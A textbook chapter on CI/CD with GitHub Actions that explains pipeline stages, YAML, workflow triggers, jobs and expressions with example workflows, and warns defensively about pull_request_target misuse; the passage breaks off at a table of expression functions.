# Chapter 34: CI/CD with GitHub Actions

Every project in this book eventually reaches the same moment: the code works on your laptop and now it has to work for everyone else. A teammate pulls your branch and the tests fail because she has a different Node version. A Friday deploy breaks BloodBridge because nobody ran the Prisma migration. The portfolio build fails on Vercel because of a lint error that your editor never showed you. None of these are hard problems. They are **repeated, manual steps** that people forget.

**CI/CD** turns those steps into a script that a server runs on every change, in a clean machine, the same way every time. When you push a branch, a robot installs the dependencies, checks formatting and types, runs the unit tests, starts a real PostgreSQL, applies the migrations, runs the end-to-end tests and builds the app. If anything fails, the pull request shows a red cross and cannot be merged. When everything is green and the change reaches `main`, the same robot builds a Docker image, deploys it and tells you where it is running.

This chapter teaches **GitHub Actions**, the CI/CD system built into GitHub, from the first five-line workflow to a complete pipeline for a full-stack app: Next.js, NestJS with PostgreSQL and Prisma 7, Flutter and FastAPI, Docker images on GitHub Container Registry, deployments to Vercel, Railway and your own server, safe database migrations, releases, Dependabot and security scanning. Chapter 32 (Git and GitHub) gave you pull requests and branches, and Chapter 33 (Docker and Docker Compose) gave you images; this chapter connects them into an automatic path from commit to production.

**What you will learn in this chapter**

- What continuous integration, continuous delivery and continuous deployment mean, and the problems they solved
- The stages of a pipeline and the order that makes it fast and safe
- GitHub Actions concepts: workflows, events, jobs, steps, runners, actions
- Enough YAML to read and write any workflow without surprises
- Triggers: `push`, `pull_request`, `workflow_dispatch`, `schedule`, releases and reusable workflows
- Expressions, contexts, outputs, conditions and the `needs` graph
- Choosing, pinning and locking third-party actions, with the current versions of the official ones
- Matrix builds, caching, artifacts, secrets, variables, environments, permissions and concurrency
- Complete workflows for Next.js, NestJS with a PostgreSQL service container and Prisma 7, Flutter, and FastAPI
- Building and pushing Docker images to GHCR, and deploying to Vercel, Railway and a VPS over SSH
- Preview deployments, safe database migrations, release automation and versioning
- Branch protection with required checks, Dependabot, security scanning
- Making pipelines faster and debugging the ones that fail

> **Analogy:** Think of a pharmaceutical factory that makes the medicines Pillpoint lists. Every batch moves along one conveyor belt through fixed inspection stations: weigh the ingredients, check the mix, test a sample in the lab, seal the box, label it, ship it to pharmacies. No batch may skip a station, and a failed test stops the belt before anything leaves the building. Your pipeline is that conveyor belt. Each commit is a batch, each job is a station, and production is the pharmacy shelf. We will come back to this factory throughout the chapter.

## 34.1 What CI/CD is and the problem it solved

### Integration hell

Imagine three developers working on BloodBridge for two weeks, each on her own branch. Aisha changes the donor model. Bilal renames a service. You add the 90-day cooldown rule. Each branch works on its own. On merge day, the three branches meet for the first time: hundreds of conflicts, tests that pass separately but fail together, and a migration that depends on a column someone else renamed. The team spends days just making the code compile again. This was so common that it had a name: **integration hell**.

The longer branches live apart, the more painful the integration. The fix sounds backwards at first: integrate **more often**, in small pieces, and let a machine check every piece automatically.

> **The problem it solved:** The term **continuous integration** appears in Grady Booch's writing on software design in the early 1990s. Kent Beck's **Extreme Programming** (late 1990s) made it a core practice: everyone integrates into the main line at least daily, and every integration is verified by an automated build with tests. Martin Fowler's article "Continuous Integration" (2000) spread the idea widely. Tools followed: **CruiseControl** (ThoughtWorks, 2001), **Hudson** (started by Kohsuke Kawaguchi at Sun Microsystems and renamed **Jenkins** in 2011), and hosted services such as **Travis CI** (2011) and **CircleCI**. In 2010, Jez Humble and David Farley's book *Continuous Delivery* extended the idea from "every change is tested" to "every change is releasable". GitHub announced **GitHub Actions** in 2018 and added CI/CD support to it in 2019, so the code, the pull requests and the pipeline finally live in one place.

### CI, continuous delivery and continuous deployment

The letters "CI/CD" hide three different promises.

| Practice | What happens automatically | What a human still does |
|---|---|---|
| **Continuous integration** (CI) | Every push and pull request is built and tested | Decides when to release and deploys by hand |
| **Continuous delivery** (CD) | CI, plus every green change on `main` is packaged and deployed to **staging**; production deploy is one click | Presses "approve" for production |
| **Continuous deployment** (also CD) | Everything above, plus every green change on `main` goes **straight to production** | Nothing; the tests are the gate |

> **Difference:** **continuous delivery vs continuous deployment.** Both build and test every change and keep `main` always releasable. In **continuous delivery**, a person makes the final decision to release (an approval button, a tag). In **continuous deployment**, there is no human gate: if the pipeline is green, the change is live minutes later. Continuous deployment needs excellent tests, monitoring and fast rollback; continuous delivery is the sensible default for most small teams and freelance projects.

```text
            Continuous integration
  ┌──────────────────────────────────────────┐
  │ push ─► install ─► lint ─► test ─► build │
  └────────────────────┬─────────────────────┘
                       │ green on main
                       ▼
            Continuous delivery
  ┌──────────────────────────────────────────┐
  │ package (Docker image) ─► deploy staging │
  │ ─► wait for human approval               │
  └────────────────────┬─────────────────────┘
                       │ approved (or automatic
                       ▼  = continuous deployment)
               deploy production
```

### What CI/CD gives you

- **Fast feedback.** You learn that you broke something five minutes after pushing, while the change is still fresh in your head, not two weeks later.
- **A clean, neutral machine.** CI starts from a fresh virtual machine every time. If it passes there, it does not depend on something that only exists on your laptop.
- **The same steps every time.** Nobody forgets `prisma migrate deploy` or `npm run lint` because nobody types them.
- **Safe merging.** Branch protection (section 34.26) blocks a pull request until the checks pass, so `main` stays green.
- **Less fear of deploying.** When deploys are small, frequent and automatic, each one is boring. Boring deploys are the goal.

> **Real-world example:** On the **portfolio site**, `npm run build` validates every field in `site.ts` with Zod. Without CI, an invalid WhatsApp number in an edit made from your phone would be discovered only when Vercel's build fails, or worse, after a broken deploy. With a CI workflow, the pull request that changes `site.ts` shows a red cross with the Zod error before anything is merged.

> **Common mistake:** Thinking CI is "a tool you install". CI is a **habit**: small branches, frequent merges into `main`, and a rule that a red `main` is fixed before anything else. A pipeline that runs on a branch which lives for a month still gives you integration hell, just with nicer logs.

> **In one line:** CI checks every change automatically, continuous delivery keeps every green change ready to release, and continuous deployment releases it without waiting for a human.

## 34.2 The stages of a pipeline

A **pipeline** is the ordered list of automatic steps between a commit and a running app. Most pipelines in this book follow the same shape:

```text
 1. checkout     get the code at the exact commit
 2. setup        install Node / Flutter / Python at a fixed version
 3. install      npm ci · flutter pub get · uv sync --frozen
 4. static       format check, lint, type-check     (seconds)
 5. unit test    fast tests, no network, no database (seconds)
 6. integration  real PostgreSQL / Redis, e2e tests  (a minute or two)
 7. build        next build · nest build · flutter build · docker build
 8. package      push image / upload artifact
 9. deploy       staging, then production (with approval)
10. verify       health check, smoke test, notify
```

### Why this order

The order follows one rule: **fail fast and cheap**. A format error should be reported in 20 seconds, not after a ten-minute Android build. So the cheapest checks run first, and the expensive ones (integration tests, builds, deploys) run only when the cheap ones pass.

| Stage | Typical command | Catches | Cost |
|---|---|---|---|
| Format | `prettier --check .` · `dart format --set-exit-if-changed .` · `ruff format --check` | Unformatted code | Seconds |
| Lint | `npm run lint` · `flutter analyze` · `ruff check` | Bugs patterns, unused code, bad imports | Seconds |
| Type-check | `tsc --noEmit` · `mypy` | Wrong types, missing fields | Seconds |
| Unit tests | `vitest run` · `jest` · `flutter test` · `pytest` | Broken logic | Seconds to a minute |
| Integration / e2e | `jest --config test/jest-e2e.json` · `playwright test` | Broken SQL, migrations, wiring | Minutes |
| Build | `next build` · `nest build` · `flutter build appbundle` | Build-only errors, missing env | Minutes |
| Deploy | `vercel deploy` · `docker push` + SSH | Configuration and infrastructure problems | Minutes |

> **Key idea:** A pipeline should run **the same commands you run locally**. If CI calls `npm run lint` and `npm test`, any developer can reproduce a CI failure by running the same two commands. Put the logic in `package.json` scripts, `Makefile`s or shell scripts, and keep the workflow file a thin list of those commands.

### What makes a good pipeline

- **Deterministic.** The same commit gives the same result. This means lock files (`package-lock.json`, `pubspec.lock`, `uv.lock`), pinned runtime versions and no network calls to random APIs in tests.
- **Fast.** Under ten minutes for a pull request is a good target; under five is excellent. Slow pipelines get ignored or bypassed.
- **Trustworthy.** A test that fails randomly (a **flaky** test) teaches everyone to click "re-run" without reading. Fix or delete flaky tests quickly.
- **Secure.** The pipeline holds deploy keys and database passwords. It must give each job only the access it needs (section 34.14).

> **Difference:** **build vs deploy.** A **build** turns source code into something runnable: the `.next` folder, `dist/main.js`, an `.aab` file, a Docker image. A **deploy** puts that runnable thing on a server where users reach it. Good pipelines **build once** and deploy the same artifact to staging and then production, instead of rebuilding for each environment. Then the thing you tested is exactly the thing you ship.

> **In one line:** A pipeline runs your project's own commands in order from cheapest to most expensive, so mistakes are caught in seconds and only verified builds are deployed.

> **From the past:** On 1 August 2012 the US trading firm **Knight Capital** deployed new trading software by hand to its eight production servers, and one server was missed. The new release reused an old feature flag, so on that one server the flag switched on long-dead code that began buying and selling shares at high speed. In about 45 minutes Knight lost around 440 million dollars and had to be rescued by outside investors. US regulators later found that the firm had no written procedure requiring a second person to check deployments. The lesson for you: a pipeline that deploys the same build the same way to every server is a safety system, not a luxury.

## 34.3 GitHub Actions: the big picture

GitHub Actions is an automation system inside GitHub. You describe the automation in YAML files in your repository, and GitHub runs them on virtual machines when something happens: a push, a pull request, a schedule, a button click.

### The six words

| Concept | What it is | Factory analogy |
|---|---|---|
| **Workflow** | One automated process, defined in one YAML file in `.github/workflows/` | One production line |
| **Event** (trigger) | What starts the workflow: `push`, `pull_request`, `schedule`, ... | A new batch arriving |
| **Job** | A group of steps that run on **one machine**. Jobs run in parallel unless you link them | One inspection station |
| **Step** | One command (`run:`) or one action (`uses:`) inside a job; steps run in order | One task at the station |
| **Runner** | The machine that executes a job: GitHub-hosted (Ubuntu, Windows, macOS) or your own | The worker at the station |
| **Action** | A reusable, packaged step that someone published, such as `actions/checkout` | A ready-made tool |

```text
 Event: pull_request opened
        │
        ▼
 Workflow  .github/workflows/ci.yml
 ┌─────────────────────────────────────────────────┐
 │ Job "lint" (runner 1)    Job "test" (runner 2)  │
 │ ┌────────────────────┐   ┌────────────────────┐ │
 │ │ step: checkout     │   │ step: checkout     │ │
 │ │ step: setup-node   │   │ step: setup-node   │ │
 │ │ step: npm ci       │   │ step: npm ci       │ │
 │ │ step: npm run lint │   │ step: npm test     │ │
 │ └─────────┬──────────┘   └─────────┬──────────┘ │
 │           └────────────┬───────────┘            │
 │                        ▼ needs: [lint, test]    │
 │               Job "build" (runner 3)            │
 └─────────────────────────────────────────────────┘
        │
        ▼
 Result: ✓ or ✗ on the commit and the pull request
```

Three facts about this picture explain most beginner confusion:

1. **Each job gets a brand-new machine.** Files created in the `lint` job do not exist in the `test` job. To pass files between jobs you use **artifacts** (section 34.12); to reuse downloads between runs you use the **cache** (section 34.11).
2. **Steps in one job share the machine.** A file written in step 3 is there in step 4. Environment variables, however, do not carry over between `run` steps unless you write them to `$GITHUB_ENV` (section 34.8).
3. **Jobs run in parallel by default.** Order them with `needs`.

### Where the files live

```text
bloodbridge/
├── .github/
│   ├── workflows/            # every .yml here is a workflow
│   │   ├── ci.yml            # runs on pull requests and pushes
│   │   ├── deploy.yml        # runs on pushes to main
│   │   ├── release.yml       # runs on version tags
│   │   └── codeql.yml        # weekly security scan
│   ├── actions/              # your own composite actions (34.24)
│   │   └── setup-project/
│   │       └── action.yml
│   ├── dependabot.yml        # dependency update bot (34.27)
│   └── CODEOWNERS            # who must review which folders
├── src/
└── package.json
```

The folder name matters exactly: `.github/workflows/`, with the dot and the plural. A workflow in any other folder is ignored without an error.

### Runners and minutes

A **GitHub-hosted runner** is a fresh virtual machine that GitHub creates for one job and destroys afterwards. It comes with Git, Docker, Node, Python, Java and many other tools preinstalled; the full list for each image is in the `actions/runner-images` repository.

| Label | Machine |
|---|---|
| `ubuntu-latest` | Ubuntu 24.04, x64 (at the time of writing) |
| `ubuntu-24.04`, `ubuntu-26.04` | A fixed Ubuntu version |
| `ubuntu-24.04-arm` | Ubuntu on ARM64 |
| `windows-latest` | Windows Server 2025 |
| `macos-latest` | macOS 26 on Apple silicon; needed for iOS builds |

For **public repositories**, standard GitHub-hosted runners are free. **Private repositories** get a monthly allowance of free minutes that depends on your plan; after that you pay per minute, and macOS minutes cost several times more than Linux minutes. Check the billing page of your account for current numbers.

A **self-hosted runner** is your own machine (a spare PC, a server, a cloud VM) running GitHub's runner program. You use one when you need special hardware, a private network or very long jobs.

> **Difference:** **GitHub-hosted vs self-hosted runners.** GitHub-hosted runners are clean, maintained and destroyed after each job, so nothing leaks between runs; you pay with minutes and a fixed set of machine sizes. Self-hosted runners use your hardware and can reach your private network, but **you** patch them, and files from one job can remain for the next. Never attach a self-hosted runner to a public repository: anyone who opens a pull request could run code on your machine.

> **Note:** GitHub Actions is not only for CI/CD. The same system can label issues, post a weekly report, resize images or sync data. Anything that reacts to a repository event or a schedule can be a workflow.

> **In one line:** An event starts a workflow; the workflow's jobs each run on a fresh runner; each job runs its steps in order, and steps are either shell commands or published actions.

## 34.4 YAML in ten minutes

Workflows are written in **YAML** (a recursive acronym for "YAML Ain't Markup Language"), a format for structured data that uses indentation instead of brackets. You met it in `pubspec.yaml` and `docker-compose.yml`. Most broken workflows are broken YAML, so it is worth learning the rules properly.

### The building blocks

```yaml
# A comment starts with #

# 1. Mappings (key: value), like a JSON object
name: CI
timeout-minutes: 10

# 2. Nesting is done with indentation: SPACES only, never tabs (2 spaces is the convention)
jobs:
  test:
    runs-on: ubuntu-latest

# 3. Sequences (lists): each item starts with "- "
branches:
  - main
  - develop

# 4. Inline ("flow") style, same meaning as above
branches: [main, develop]
env: { NODE_ENV: test, CI: true }

# 5. A list of mappings: this is what "steps" is
steps:
  - name: Install
    run: npm ci
  - name: Test
    run: npm test
```

The equivalent JSON helps you see the structure:

```json
{
  "steps": [
    { "name": "Install", "run": "npm ci" },
    { "name": "Test", "run": "npm test" }
  ]
}
```

### Scalars: strings, numbers and booleans

YAML guesses the type of a plain value. Usually that is convenient; sometimes it is a trap.

| You write | YAML reads | Trap |
|---|---|---|
| `node-version: 24` | the number 24 | Fine |
| `python-version: 3.10` | the number **3.1** | Python 3.1 does not exist; quote it: `'3.10'` |
| `flutter-version: 3.40.0` | the string `3.40.0` (two dots cannot be a number) | Fine, but quote for consistency |
| `enabled: yes` | `true` in older YAML 1.1 parsers, the string `yes` in YAML 1.2 | Write `true` / `false` |
| `country: NO` | `false` in YAML 1.1 (the famous "Norway problem") | Quote it: `'NO'` |
| `cron: 0 2 * * *` | invalid: `*` starts an alias | Quote it: `'0 2 * * *'` |
| `run: echo "a: b"` | fine, the colon is inside quotes | `run: echo a: b` breaks the mapping |

> **Tip:** When in doubt, quote. Single quotes (`'...'`) take the text literally; double quotes (`"..."`) allow escapes such as `\n`. Version numbers, cron expressions and anything with `: `, `#`, `*`, `&` or `{` should be quoted.

### Multi-line strings

Shell scripts in `run:` are often several lines. YAML has two block styles:

```yaml
steps:
  # | (literal block): keeps every newline. Each line is a separate shell command.
  - name: Build and list output
    run: |
      npm run build
      ls -la dist

  # > (folded block): joins lines with spaces. One long command, written on several lines.
  - name: Build the Android bundle
    run: >
      flutter build appbundle --release
      --build-number=${{ github.run_number }}
      --obfuscate --split-debug-info=build/symbols
```

> **Difference:** **`|` vs `>` in YAML.** The **literal** block `|` keeps line breaks, so three lines are three commands. The **folded** block `>` turns line breaks into spaces, so three lines are one command; it is the clean way to write a long command with many flags. If you use `|` for a long command, end each line with `\` as in Bash.

### Anchors and the `on` key

YAML has **anchors** (`&name`) and **aliases** (`*name`) for reusing a block. GitHub Actions supports them in workflow files, but many teams avoid them because they make files harder to read; reusable workflows and composite actions (section 34.24) are the usual way to share steps.

One more surprise: `on` (the trigger key) is read as the boolean `true` by YAML 1.1 parsers. GitHub's parser handles it correctly, so write `on:` normally. You will only notice this if you load a workflow with a generic YAML library in a script and find a key called `True`.

> **Common mistake:** Mixing tabs and spaces, or indenting a step's `with:` at the wrong level. The result is either a syntax error ("You have an error in your yaml syntax on line 14") or, worse, a valid file that means something else, such as `with:` attached to the wrong step. Turn on "render whitespace" in your editor, install the **GitHub Actions** extension for VS Code (it validates workflow files and autocompletes action inputs), and run **actionlint** (section 34.30) before you push.

> **Try it:** Paste any workflow file into a YAML-to-JSON converter, or run `python3 -c "import sys, yaml, json; print(json.dumps(yaml.safe_load(sys.stdin), indent=2))" < .github/workflows/ci.yml`. Seeing the JSON makes indentation mistakes obvious.

> **In one line:** YAML is indentation-based JSON: mappings with `key: value`, lists with `- `, quotes for anything that looks like a number or contains special characters, and `|` or `>` for multi-line scripts.

## 34.5 Your first workflow, line by line

Create this file in the portfolio repository:

```yaml
# .github/workflows/ci.yml
name: CI                                   # 1. shown in the Actions tab

on:                                        # 2. when to run
  push:
    branches: [main]
  pull_request:

permissions:                               # 3. what the automatic token may do
  contents: read

jobs:                                      # 4. one or more jobs
  check:                                   # 5. job id (letters, digits, - and _)
    name: Lint, type-check, test, build    # 6. display name of the job
    runs-on: ubuntu-latest                 # 7. which runner
    timeout-minutes: 15                    # 8. kill the job if it hangs

    steps:                                 # 9. run in order on the same machine
      - name: Check out the code
        uses: actions/checkout@v7          # 10. an action, at major version 7

      - name: Set up Node.js
        uses: actions/setup-node@v7
        with:                              # 11. inputs for the action
          node-version-file: .nvmrc        #     read the version from the repo
          cache: npm                       #     cache ~/.npm between runs

      - run: npm ci                        # 12. a shell command
      - run: npm run lint
      - run: npm run typecheck
      - run: npm test
      - run: npm run build
```

1. **`name`** is the label in the Actions tab and in status checks. Without it, GitHub shows the file path.
2. **`on`** lists the events. This workflow runs for every push to `main` and for every pull request (opened, updated with new commits, or reopened).
3. **`permissions`** limits the automatic `GITHUB_TOKEN` (section 34.14). `contents: read` is all a test job needs.
4. **`jobs`** is a mapping from job id to job.
5. The **job id** (`check`) is used by other jobs in `needs` and in expressions.
6. The job **`name`** appears in the pull request's checks list, and it is the name you select as a **required check** in branch protection.
7. **`runs-on`** picks the runner label.
8. **`timeout-minutes`** stops a stuck job. The default is 360 minutes, which can burn a whole month of private-repository minutes on one hung test.
9. **`steps`** run top to bottom. If one fails (non-zero exit code), the remaining steps are skipped and the job fails.
10. **`uses`** runs a published action. `actions/checkout@v7` means the `actions/checkout` repository on GitHub at the tag `v7`. Without checkout, the runner has **no code at all**.
11. **`with`** passes inputs to the action. Every action documents its inputs in its README and `action.yml`.
12. **`run`** executes a command in the default shell, `bash` on Linux and macOS runners (with `-e`, so the step stops at the first failing command) and PowerShell on Windows.

And the version file it reads:

```text
# .nvmrc
26
```

> **Tip:** Keep the Node version in **one** place. `node-version-file: .nvmrc` makes CI use the same version as `nvm use` on your laptop (Chapter 3) and the same major version as your Dockerfile's `FROM node:26-slim`. When you upgrade Node, you change one file and CI follows.

### Push it and watch it run

```bash
git switch -c ci/add-workflow
git add .github/workflows/ci.yml .nvmrc
git commit -m "ci: add lint, typecheck, test and build workflow"
git push -u origin ci/add-workflow
gh pr create --fill                        # open a pull request from the terminal
```

On GitHub, the pull request shows a yellow dot ("in progress"), then a green tick or a red cross next to **CI / Lint, type-check, test, build**. Click **Details** to open the run. Each step is a collapsible section with its full log; the failing step is expanded automatically and the error line is highlighted.

The GitHub CLI shows the same information in the terminal:

```bash
gh run list                    # recent runs: status, workflow, branch, event
gh run watch                   # follow the current run live
gh run view                    # summary of a run (choose interactively)
gh run view --log-failed       # only the logs of the failed steps
gh run rerun --failed          # re-run only the jobs that failed
gh workflow list               # workflows in this repository
gh workflow run ci.yml         # trigger a workflow that has workflow_dispatch
```

### What the runner did

Behind the green tick, the runner went through these steps:

```text
1. GitHub receives the pull_request event
2. It finds every workflow whose "on:" matches the event
3. For each job, it requests a runner with label "ubuntu-latest"
4. A fresh VM boots; the runner program downloads the actions
   (checkout@v7, setup-node@v7) at the requested versions
5. "Set up job" step: prints runner image version, token permissions
6. Your steps run in order; each exit code decides pass or fail
7. "Post" steps run (setup-node saves the npm cache)
8. "Complete job": the VM is destroyed, the result is reported
```

> **Common mistake:** Forgetting `actions/checkout`. The runner starts with an empty working directory, so `npm ci` fails with "npm error code ENOENT ... package.json". Checkout is almost always the first step of every job.

> **Common mistake:** Using `npm install` in CI. It can rewrite `package-lock.json` and install different versions on different days. `npm ci` installs exactly the lock file, fails if the lock file and `package.json` disagree, and is faster on a clean machine. The same rule applies to `flutter pub get --enforce-lockfile` and `uv sync --frozen`.

> **In one line:** A workflow file names its triggers, limits the token's permissions and lists jobs; each job picks a runner and runs checkout, setup, install and your project's own scripts.

## 34.6 Events and triggers

The `on:` key decides **when** a workflow runs. A workflow can listen to many events, and most events accept **filters**.

### `push` and `pull_request`

```yaml
on:
  push:
    branches: [main, 'release/**']    # only these branches (glob patterns)
    tags: ['v*']                      # also run for tags such as v1.4.0
    paths-ignore:                     # skip the run if ONLY these files changed
      - '**.md'
      - 'docs/**'

  pull_request:
    branches: [main]                  # PRs whose TARGET (base) branch is main
    types: [opened, synchronize, reopened, ready_for_review]
    paths:                            # run only if one of these changed
      - 'apps/api/**'
      - 'package-lock.json'
```

| Filter | Meaning |
|---|---|
| `branches` / `branches-ignore` | For `push`: the branch pushed to. For `pull_request`: the **base** branch the PR wants to merge into |
| `tags` / `tags-ignore` | Run for pushed tags that match |
| `paths` / `paths-ignore` | Run only if the changed files match (or do not only match) the patterns |
| `types` | Which activity: `opened`, `synchronize` (new commits pushed), `reopened`, `closed`, `labeled`, `ready_for_review` ... The default for `pull_request` is `opened`, `synchronize` and `reopened` |

Patterns use globs: `*` matches anything except `/`, `**` matches anything including `/`, and a leading `!` excludes (inside `branches` or `paths` lists).

> **Difference:** **`push` vs `pull_request`.** A `push` run tests the commit you pushed, on that branch. A `pull_request` run tests a **merge commit**: GitHub creates a temporary commit that merges the PR branch into the target branch and checks that out. So a `pull_request` run answers "will `main` still work after merging?", which is the question that matters. Running both on every branch doubles your minutes; the usual setup is `pull_request` for review, and `push` only on `main` (and tags).

> **Difference:** **`paths` filter vs `if:` condition.** A `paths` filter decides whether the **workflow** runs at all. If it does not run, its checks never appear on the PR, and a **required** check waits forever ("Expected — waiting for status"). For required checks in a monorepo, either keep the workflow always running and skip jobs inside it with `if:` plus a changed-files check, or use a small "gate" job that always reports success when nothing relevant changed.

### Manual runs: `workflow_dispatch`

```yaml
on:
  workflow_dispatch:
    inputs:
      environment:
        description: Where to deploy
        type: choice
        options: [staging, production]
        default: staging
      run-migrations:
        description: Apply Prisma migrations before deploying
        type: boolean
        default: true
```

This adds a **Run workflow** button in the Actions tab with a form. Inputs are read as `${{ inputs.environment }}` and `${{ inputs.run-migrations }}`. Input types are `string`, `boolean`, `choice`, `number` and `environment`. From the terminal:

```bash
gh workflow run deploy.yml -f environment=production -f run-migrations=true
```

### Schedules: `schedule`

```yaml
on:
  schedule:
    - cron: '30 21 * * *'     # every day at 21:30 UTC = 02:30 in Pakistan (UTC+5)
    - cron: '0 6 * * 1'       # every Monday at 06:00 UTC
```

The cron syntax is the same five fields as Linux cron (Chapter 3). Three rules surprise people: schedules are always in **UTC**; they run on the latest commit of the **default branch** only; and at busy times (the start of every hour) runs can be delayed or, rarely, dropped. In public repositories, scheduled workflows are disabled automatically after 60 days without repository activity.

> **Real-world example:** **NOX** depends on a third-party SMS gateway for alert fallbacks. A scheduled workflow runs a small smoke test every morning against the staging API (log in, fetch one device, send a test alert to a test number) and opens an issue if it fails. The team knows the gateway changed its API before a customer does.

### Other useful events

| Event | When it fires | Typical use |
|---|---|---|
| `release` (`types: [published]`) | A GitHub Release is published | Build and upload release files, publish a package |
| `workflow_call` | Another workflow calls this one | Reusable workflows (section 34.24) |
| `workflow_run` | Another workflow finished | Deploy after CI completes; post results |
| `merge_group` | A PR enters the **merge queue** | Run required checks on the queued merge |
| `issues`, `issue_comment` | Issue or comment activity | Triage bots, labelling |
| `repository_dispatch` | An external system calls the GitHub API | Trigger a rebuild when your CMS changes |
| `pull_request_target` | Like `pull_request`, but runs with the **base** repository's permissions and secrets | Labelling PRs from forks; dangerous, see below |

> **Warning:** `pull_request_target` runs with your repository's secrets and a write-capable token, **even for pull requests from strangers' forks**. If such a workflow checks out and runs the fork's code (`npm ci` runs install scripts; `npm test` runs anything), an attacker can steal every secret. This pattern is called a **"pwn request"** and has caused real supply-chain incidents. Since `actions/checkout` v7 (June 2026, with the same protection backported to older major tags), checkout refuses to fetch fork pull request code in `pull_request_target` and `workflow_run` workflows unless you add the deliberately scary input `allow-unsafe-pr-checkout`. GitHub has also announced that `pull_request_target` will be **blocked by default in public repositories from 2 December 2026** unless an Actions event policy explicitly allows it. For normal CI, use `pull_request`, which gives fork PRs a read-only token and no secrets.

### Skipping a run

Put `[skip ci]`, `[ci skip]`, `[no ci]`, `[skip actions]` or `[actions skip]` in the commit message (or the PR title for squash merges) and `push` and `pull_request` workflows will not run for it. Use it for typo fixes in documentation, not as a way around failing tests.

> **In one line:** `on:` picks the events, filters such as `branches`, `paths` and `types` narrow them, `workflow_dispatch` adds a button, `schedule` runs on UTC cron, and `pull_request_target` is a privileged trigger you should avoid.

## 34.7 Jobs, steps and runners

### Ordering jobs with `needs`

```yaml
jobs:
  lint:
    runs-on: ubuntu-latest
    steps: [...]

  test:
    runs-on: ubuntu-latest
    steps: [...]

  build:
    needs: [lint, test]          # waits for both; skipped if either fails
    runs-on: ubuntu-latest
    steps: [...]

  deploy:
    needs: build
    if: github.ref == 'refs/heads/main'   # only on main, never on PRs
    runs-on: ubuntu-latest
    steps: [...]
```

```text
  lint ──┐
         ├──► build ──► deploy (main only)
  test ──┘
```

`lint` and `test` start at the same time on two runners. `build` starts when both succeed. If `lint` fails, `build` and `deploy` are **skipped**, and the run is marked failed.

### Job-level settings

```yaml
jobs:
  api-test:
    name: API tests (Node ${{ matrix.node }})  # display name; may use expressions
    runs-on: ubuntu-latest
    timeout-minutes: 20                 # default 360
    continue-on-error: false            # true = a failure does not fail the run
    environment: staging                # deployment environment (34.13)
    concurrency: api-test-${{ github.ref }}   # 34.15
    permissions:                        # override the token permissions for this job
      contents: read
    env:                                # variables for every step in this job
      NODE_ENV: test
      TZ: UTC
    defaults:
      run:
        working-directory: apps/api     # every run: step starts in this folder
        shell: bash
    outputs:                            # values other jobs can read (34.8)
      version: ${{ steps.ver.outputs.version }}
    services:                           # side containers such as PostgreSQL (34.17)
      postgres:
        image: postgres:17
    steps: [...]
```

### Step-level settings

```yaml
steps:
  - name: Run unit tests                  # shown in the log
    id: unit                              # needed to read this step's outputs
    if: ${{ !cancelled() }}               # condition (34.8)
    working-directory: apps/api           # overrides the default
    shell: bash
    env:                                  # variables for this step only
      LOG_LEVEL: warn
    timeout-minutes: 5
    continue-on-error: true               # keep going even if this step fails
    run: npm test -- --reporter=dot
```

> **Difference:** **job vs step.** A **job** is a separate machine: jobs can run in parallel, have their own runner, services, environment and permissions, and share nothing on disk. A **step** is one command inside a job: steps run one after another on the same machine and share the filesystem. Split work into jobs when you want parallelism or isolation; keep it in steps when later work needs the files earlier work produced.

> **Difference:** **`uses` vs `run` in a step.** `run:` executes shell commands you write. `uses:` executes an **action**, someone's packaged code with typed inputs (`with:`) and outputs. A step has exactly one of the two. Prefer `run:` with your own scripts for project logic, and `uses:` for setup work that is tedious to script (checkout, installing a runtime, caching, logging in to a registry).

### Shells and the error flag

On Linux and macOS, a `run:` step with no `shell:` runs as `bash -e {0}`: the shell stops at the first command that fails. If you set `shell: bash` explicitly, GitHub runs `bash --noprofile --norc -eo pipefail {0}`, which also fails when a command in the middle of a pipe fails.

```yaml
- name: Count failing tests
  shell: bash                    # adds -o pipefail
  run: npm test 2>&1 | tee test.log   # without pipefail, tee's success hides npm's failure
```

> **Tip:** Set `defaults: run: shell: bash` at the top of the workflow. You get `pipefail` everywhere, which is what `set -euo pipefail` does in the shell scripts of Chapter 3.

### Monorepos: `working-directory`

BloodBridge keeps the API, the web dashboard and the mobile app in one repository:

```text
bloodbridge/
├── apps/
│   ├── api/          # NestJS + Prisma
│   ├── web/          # Next.js admin dashboard
│   └── mobile/       # Flutter
└── .github/workflows/
    ├── api.yml       # on.paths: apps/api/**
    ├── web.yml       # on.paths: apps/web/**
    └── mobile.yml    # on.paths: apps/mobile/**
```

Each workflow sets `defaults.run.working-directory` to its app folder, and `paths` filters keep a CSS change from triggering the Android build. Actions do **not** use `working-directory`; give them paths explicitly (for example `cache-dependency-path: apps/api/package-lock.json`).

> **Common mistake:** Setting `working-directory: apps/api` and then wondering why `actions/setup-node` cannot find the lock file for caching, or why `upload-artifact` uploads nothing. `working-directory` affects only `run:` steps. Action inputs are relative to the repository root.

> **In one line:** Jobs are parallel machines ordered with `needs`; steps are sequential commands on one machine; set timeouts, environment variables, working directories and shells at the workflow, job or step level.

## 34.8 Expressions, contexts and passing data

### Expressions

Anything inside `${{ ... }}` is an **expression**, evaluated by GitHub before the step runs. The result is pasted into the YAML as text.

```yaml
env:
  IS_MAIN: ${{ github.ref == 'refs/heads/main' }}
  IMAGE: ghcr.io/${{ github.repository }}:${{ github.sha }}
```

In `if:` conditions you may leave out the `${{ }}`: `if: github.event_name == 'push'`. Expressions support `==`, `!=`, `<`, `>`, `&&`, `||`, `!`, parentheses, string literals in **single quotes**, numbers, `true`, `false` and `null`.

### Contexts

A **context** is an object of information that expressions can read.

| Context | Contains | Example |
|---|---|---|
| `github` | The event and repository | `github.sha`, `github.ref`, `github.ref_name`, `github.event_name`, `github.actor`, `github.repository`, `github.run_number`, `github.event.pull_request.number` |
| `env` | Variables set with `env:` | `env.NODE_ENV` |
| `vars` | Configuration variables (34.13) | `vars.API_URL` |
| `secrets` | Encrypted secrets (34.13) | `secrets.VERCEL_TOKEN` |
| `inputs` | `workflow_dispatch` / `workflow_call` inputs | `inputs.environment` |
| `matrix` | The current matrix values (34.10) | `matrix.node` |
| `steps` | Outputs and results of earlier steps in this job | `steps.meta.outputs.tags`, `steps.unit.outcome` |
| `needs` | Outputs and results of jobs this job needs | `needs.build.outputs.version`, `needs.test.result` |
| `job`, `runner` | The current job and machine | `runner.os`, `runner.temp`, `job.status` |

> **Tip:** To see everything a context contains, add a debug step: `run: echo '${{ toJSON(github.event) }}'`. Remove it afterwards: event payloads can contain e-mail addresses and other details you do not want in public logs.

### Functions

| Function | Use |
|---|---|
